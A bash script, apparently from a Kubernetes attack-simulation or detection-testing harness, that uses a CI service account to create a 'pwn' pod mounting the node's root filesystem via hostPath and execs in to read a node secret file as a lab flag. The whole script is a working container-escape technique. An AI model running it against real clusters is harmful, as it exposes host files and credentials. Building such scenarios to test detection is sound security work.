#!/usr/bin/env bash
# S3 / variant B: mount hostPath /, keep the pod running, then exec in to read
# the node file. Exec footprint instead of logs.
SCENARIO="s3-hostpath"; VARIANT="b"; NS="build"; SA="ci"
source "$(dirname "${BASH_SOURCE[0]}")/../lib.sh"
RUN_ID="${SCENARIO}-${VARIANT}-$(rid)"
POD="pwn-${VARIANT}-$(rid | tr '[:upper:]' '[:lower:]')"
make_kubeconfig "$NS" "$SA"

START=$(ts); echo "[$RUN_ID] start"
cat <<EOF | k apply -f - >/dev/null 2>&1 || true
apiVersion: v1
kind: Pod
metadata:
  name: $POD
  namespace: $NS
spec:
  restartPolicy: Never
  containers:
  - name: c
    image: busybox:1.36
    command: ["sleep", "3600"]
    volumeMounts:
    - {name: host, mountPath: /host, readOnly: true}
  volumes:
  - name: host
    hostPath: {path: /, type: Directory}
EOF
for _ in $(seq 30); do [[ "$(k get pod "$POD" -o jsonpath='{.status.phase}' 2>/dev/null || true)" == Running ]] && break; sleep 2; done
FLAG=$(kexec "$POD" -- cat /host/node-secret-s3.txt 2>/dev/null || true)
END=$(ts)

[[ "$FLAG" == FLAG-* ]] && G=yes || G=no
echo "[$RUN_ID] end goal=$G recovered='$FLAG'"
record_run "$G"
k delete pod "$POD" --wait=false --ignore-not-found >/dev/null 2>&1 || true   # teardown, outside the run window
